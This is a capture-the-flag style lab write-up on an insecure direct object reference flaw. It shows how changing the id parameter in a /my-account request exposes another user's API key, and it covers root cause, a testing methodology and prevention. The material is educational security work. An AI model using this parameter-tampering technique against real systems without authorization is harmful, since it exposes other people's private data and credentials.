## Lab Overview

**Vulnerability:** User ID Controlled by Request Parameter

**Category:** Horizontal Privilege Escalation / Broken Access Control / IDOR

---

# Goal

Obtain **Carlos's API key** to submit the lab solution.

---

# Recon

The application provided:

- Username: `wiener`
    
- Password: `peter`
    

After login, the account page was accessed:

```http
GET /my-account?id=wiener
```

The request contained a user-controlled parameter:

```text
id=wiener
```

---

# Testing

The `id` parameter appeared to control which user's account data was displayed.

Original request:

```http
GET /my-account?id=wiener
```

Response:

```text
Wiener's account information
```

The parameter was modified:

```http
GET /my-account?id=carlos
```

---

# Exploitation

The application returned Carlos's account information without verifying ownership.

Response contained:

```text
Carlos's API key
```

The API key was extracted and used to submit the solution.

---

# Root Cause

The application trusted the user-controlled `id` parameter and used it to identify the account without checking whether the logged-in user was authorized to access that account.

The server checked:

```text
Is the user authenticated?
```

But failed to check:

```text
Does this user own this account?
```

---

# Vulnerability Flow

Normal behavior:

```
Wiener Session
      |
      ↓
/my-account?id=wiener
      |
      ↓
Wiener's Data
```

Attack:

```
Wiener Session
      |
      ↓
/my-account?id=carlos
      |
      ↓
Carlos's Data
```

---

# Impact

An attacker can:

- Access other users' private information.
    
- Extract sensitive data.
    
- View API keys.
    
- Access account details.
    
- Potentially perform account takeover depending on exposed data.
    

---

# Testing Methodology

When testing similar vulnerabilities:

1. Look for parameters controlling user objects:
    

```
id
user
username
account
user_id
profile
```

2. Capture requests using Burp Suite.
    
3. Modify the identifier:
    

Example:

Before:

```http
GET /my-account?id=wiener
```

After:

```http
GET /my-account?id=carlos
```

4. Check whether another user's data is returned.
    

---

# Prevention

- Never trust user-controlled object identifiers.
    
- Perform server-side authorization checks.
    
- Verify object ownership before returning data.
    

Example:

```text
Requested Object Owner

=

Authenticated User
```

---

# Key Takeaways

- Changing an ID parameter is one of the simplest IDOR tests.
    
- Authentication does not mean authorization.
    
- Every request must verify that the user has permission to access the requested object.
    
- User-controlled identifiers should never be trusted without ownership checks.